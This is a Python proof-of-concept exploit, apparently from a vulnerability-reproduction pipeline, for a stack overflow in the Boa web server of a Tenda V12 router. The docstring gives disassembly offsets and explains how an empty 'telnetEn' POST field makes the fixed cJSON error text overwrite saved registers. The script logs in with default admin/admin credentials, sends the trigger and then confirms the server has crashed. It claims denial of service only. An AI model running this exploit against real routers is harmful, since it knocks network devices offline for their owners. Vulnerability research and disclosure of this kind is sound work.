#!/usr/bin/env python3
"""VULN-v12-bof4-formsettelnet -- Tenda V12 V56.1.1.11 /boaform/formSetTelnet
stack overflow via the cJSON error-response buffer (Boa crash).

Component: vendor Boa (Boa/0.93.15, /bin/boa, unmodified MIPS32 big-endian binary)
Handler  : formSetTelnet @ 0x4c3338 (URL /boaform/formSetTelnet), registered at
           0x425d64 (boaFormDefine("formSetTelnet", formSetTelnet))

The handler answers with a cJSON document built on the stack.  On any error path
it fills a 0x28-byte block (the message) and then serialises
    {"errCode": 1, "errStatus": "<message>"}
with cJSON_Print() and copies the result with an unbounded strcpy() into a
0x40-byte local buffer (memset @0x4c33a0, dest $fp+0xac):

  frame: 0x4c3344 addiu $sp,$sp,-0xf8
         0x4c3348 sw $ra,0xf4($sp)
         0x4c334c sw $fp,0xf0($sp)
  buffers: $fp+0x28 (0x64)  error message
           $fp+0x8c (0x1d)  mib chain 0x164 record
           $fp+0xac (0x40)  response buffer   <- strcpy@0x4c37a8
  saved $fp at $fp+0xf0 -> 0x44 (68) bytes past the response buffer
  saved $ra at $fp+0xf4 -> 0x48 (72) bytes past the response buffer

The error JSON for the request-controlled branch
  boaGetVar("telnetEn") first byte == 0  ->  memcpy(fp+0x28,
      "The configuration parameter is invalid!", 0x28)  -> 0x4c36cc cJSON tail
is 74 characters + NUL:
  {\n\t"errCode":\t1,\n\t"errStatus":\t"The configuration parameter is invalid!"\n}
which copies 75 bytes into the 64-byte buffer: bytes 68..71 overwrite the saved
$fp with "id!\"" (0x69642122), bytes 72..74 overwrite the saved $ra first three
bytes with "\n}"+NUL (0x0a7d00), the fourth byte is left from the old stack word.
The epilogue (0x4c3810) reloads both and `jr $ra` jumps to 0x0a7d0020 -> SIGSEGV.

Other paths into the same cJSON tail:
  - mib_chain_get(0x164,0,fp+0x8c) == 0 -> "Configuration error, please try again!"
    (0x27 bytes; JSON 73 chars) -> saved $ra becomes 0x7d003620.
  - telnetEn value not starting with '0'/'1'        -> same invalid-message JSON.
  (In this image chain 0x164 is empty, so any POST reaches an error JSON; the
   empty/missing telnetEn branch does not depend on the MIB state at all.)

Boundary / honesty: the overflow bytes are the fixed cJSON error text.  The
request controls WHETHER the overflow happens, not its content -> the provable
impact is a Boa crash (DoS); no RCE is claimed.

Usage:
    python3 poc/vuln-v12-bof4-formsettelnet.py --target http://127.0.0.1:57025

Every request carries the X-Repro-Nonce header (from $REPRO_NONCE).
"""
import argparse
import json
import os
import socket
import sys
import traceback
import urllib.parse

DEFAULT_USER = "admin"
DEFAULT_PASS = "admin"


def nonce():
    return os.environ.get("REPRO_NONCE", "").strip()


class Resp:
    def __init__(self, raw):
        self.raw = raw
        self.status = None
        self.headers = {}
        self.body = raw
        if raw.startswith(b"HTTP/"):
            head, _, body = raw.partition(b"\r\n\r\n")
            self.body = body
            lines = head.split(b"\r\n")
            parts = lines[0].split(b" ")
            if len(parts) >= 2 and parts[1].isdigit():
                self.status = int(parts[1])
            for ln in lines[1:]:
                if b":" in ln:
                    k, v = ln.split(b":", 1)
                    self.headers[k.decode("latin1").strip().lower()] = \
                        v.decode("latin1").strip()

    @property
    def location(self):
        return self.headers.get("location", "")

    def text(self, limit=200):
        return self.body[:limit].decode("latin1", "replace").replace("\n", " ")


def http_raw(host, port, method, path, headers=None, body=b"", timeout=8):
    hdrs = {"Host": "%s:%s" % (host, port), "Connection": "close"}
    if nonce():
        hdrs["X-Repro-Nonce"] = nonce()
    for k, v in (headers or {}).items():
        hdrs[k] = v
    if body:
        hdrs["Content-Length"] = str(len(body))
    req = ("%s %s HTTP/1.0\r\n" % (method, path)).encode("latin1")
    for k, v in hdrs.items():
        req += ("%s: %s\r\n" % (k, v)).encode("latin1")
    req += b"\r\n" + body
    try:
        with socket.create_connection((host, port), timeout=timeout) as s:
            s.settimeout(timeout)
            s.sendall(req)
            data = b""
            while True:
                try:
                    chunk = s.recv(65536)
                except socket.timeout:
                    break
                if not chunk:
                    break
                data += chunk
        return Resp(data), None
    except Exception as e:
        return None, "%s: %s" % (type(e).__name__, e)


def post_form(host, port, path, fields, timeout=10):
    body = urllib.parse.urlencode(fields, encoding="latin1").encode("latin1")
    return http_raw(host, port, "POST", path,
                    headers={"Content-Type": "application/x-www-form-urlencoded"},
                    body=body, timeout=timeout)


def login(host, port, user, password):
    return post_form(host, port, "/boaform/admin/formLogin",
                     {"save": "Login", "username": user, "password": password,
                      "timezone": "0", "dst_enabled": "0",
                      "submit-url": "/admin/login.asp"})


def is_alive(host, port, timeout=2.0):
    r, err = http_raw(host, port, "GET", "/admin/login.asp", timeout=timeout)
    return bool(r is not None and r.status == 200)


class Checks:
    def __init__(self):
        self.items = []

    def add(self, name, ok, evidence=""):
        ok = bool(ok)
        self.items.append({"name": name, "ok": ok, "evidence": str(evidence)[:400]})
        print(("[PASS] " if ok else "[FAIL] ") + name +
              (": " + str(evidence)[:400] if evidence else ""))
        return ok

    @property
    def all_ok(self):
        return bool(self.items) and all(i["ok"] for i in self.items)


def finish(verdict, evidence, code=None):
    verdict = verdict if verdict in ("PASS", "FAIL", "UNVERIFIED") else "UNVERIFIED"
    evidence = str(evidence).replace("\n", " ").strip()
    if verdict == "PASS" and not evidence:
        verdict, evidence = "FAIL", "PASS 缺少证据说明"
    print("REPRO_VERDICT: %s %s" % (verdict, evidence))
    if code is None:
        code = 0 if verdict == "PASS" else (4 if verdict == "UNVERIFIED" else 1)
    sys.exit(code)


# Offsets from the strcpy destination ($fp+0xac) to the saved frame slots.
OFF_SAVED_FP = 0x44     # 68 bytes  (0xf0 - 0xac)
OFF_SAVED_RA = 0x48     # 72 bytes  (0xf4 - 0xac)
BUF_SIZE = 0x40         # 64 bytes  (memset @0x4c33a0)
PATH = "/boaform/formSetTelnet"

# request-controlled branch: first byte of telnetEn == 0 -> invalid parameter JSON
TRIGGER_FIELDS = {"telnetEn": "", "submit-url": "/telnet.asp"}

# control: a different /boaform handler whose cJSON reply is small and returns 200
CONTROL_PATH = "/boaform/formSetLanIpv6"
CONTROL_FIELDS = {
    "dhcpMode": "1",
    "dhcpRangeStart": "fd00::2",
    "dhcpRangeEnd": "fd00::ff",
    "DNSSwitch": "1",
    "DNS2": "",
    "DNS1": "fd00::1",
}


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--target", required=True, help="host or http://host:port")
    ap.add_argument("--port", type=int, default=None)
    ap.add_argument("--user", default=DEFAULT_USER)
    ap.add_argument("--password", default=DEFAULT_PASS)
    ap.add_argument("--json", action="store_true")
    args = ap.parse_args()

    host, port = args.target, args.port
    if "://" in host:
        host = host.split("://", 1)[1]
    if port is None and host.count(":") == 1:
        host, p = host.rsplit(":", 1)
        port = int(p)
    if port is None:
        port = 80
    host = host.strip("/")
    print("target=%s port=%s path=%s" % (host, port, PATH))

    checks = Checks()

    if not checks.add("基线：/admin/login.asp HTTP 200（Boa 在线）", is_alive(host, port)):
        finish("FAIL", "Boa 未在 %s:%s 响应登录页（服务未就绪或已崩溃）" % (host, port))

    r, err = login(host, port, args.user, args.password)
    st = r.status if r is not None else 0
    checks.add("登录 admin/admin 成功",
               r is not None and st in (200, 301, 302),
               "HTTP %s location=%s %s" % (st, r.location if r else "", err or ""))

    # control: another handler's small cJSON answer still gets 200 and Boa stays up
    r, err = post_form(host, port, CONTROL_PATH, CONTROL_FIELDS)
    st = r.status if r is not None else 0
    ok = (r is not None and st == 200 and b"errCode" in r.body and is_alive(host, port))
    checks.add("对照：POST /boaform/formSetLanIpv6（DNS1=fd00::1）→ 200 errCode 且 Boa 存活",
               ok, "HTTP %s body=%r %s" % (st, r.text(80) if r else "", err or ""))

    # trigger: empty telnetEn -> invalid-parameter JSON (74 chars) overflows 64B buffer
    r, err = post_form(host, port, PATH, TRIGGER_FIELDS)
    st = r.status if r is not None else 0
    closed = (r is None) or (st is None) or (st == 0)
    checks.add("触发：POST /boaform/formSetTelnet telnetEn=（空）→ 连接无响应断开",
               closed, "status=%s raw=%d err=%s" % (st, len(r.raw) if r else 0, err or ""))

    dead = True
    probe = []
    for _ in range(3):
        if is_alive(host, port, timeout=1.5):
            dead = False
            probe.append("alive")
            break
        probe.append("connect-failed")
    checks.add("触发后 Boa 进程死亡（随后的 /admin/login.asp 连接失败）", dead,
               "probes=%s" % ",".join(probe))

    if args.json:
        print(json.dumps({"checks": checks.items}, ensure_ascii=False, indent=2))

    ok = checks.all_ok
    evidence = (
        "formSetTelnet cJSON error reply: strcpy@0x4c37a8(fp+0xac, 0x40B buffer) of "
        "cJSON_Print output (74 chars with errStatus \"The configuration parameter is invalid!\") "
        "overwrites saved $fp@fp+0xf0 (offset 68) and saved $ra@fp+0xf4 (offset 72) -> jr $ra to "
        "0x0a7d0020 (SIGSEGV); control POST /boaform/formSetLanIpv6 DNS1=fd00::1 -> HTTP 200 errCode, "
        "Boa alive; trigger POST /boaform/formSetTelnet telnetEn= (empty) -> connection closed, later "
        "3x GET /admin/login.asp connect-failed (Boa dead)"
    )
    finish("PASS" if ok else "FAIL", evidence if ok else
           "formSetTelnet overflow check failed: " + "; ".join(
               i["name"] for i in checks.items if not i["ok"]))


if __name__ == "__main__":
    try:
        main()
    except SystemExit:
        raise
    except Exception as e:
        traceback.print_exc()
        finish("FAIL", "PoC 异常: %s: %s" % (type(e).__name__, e))
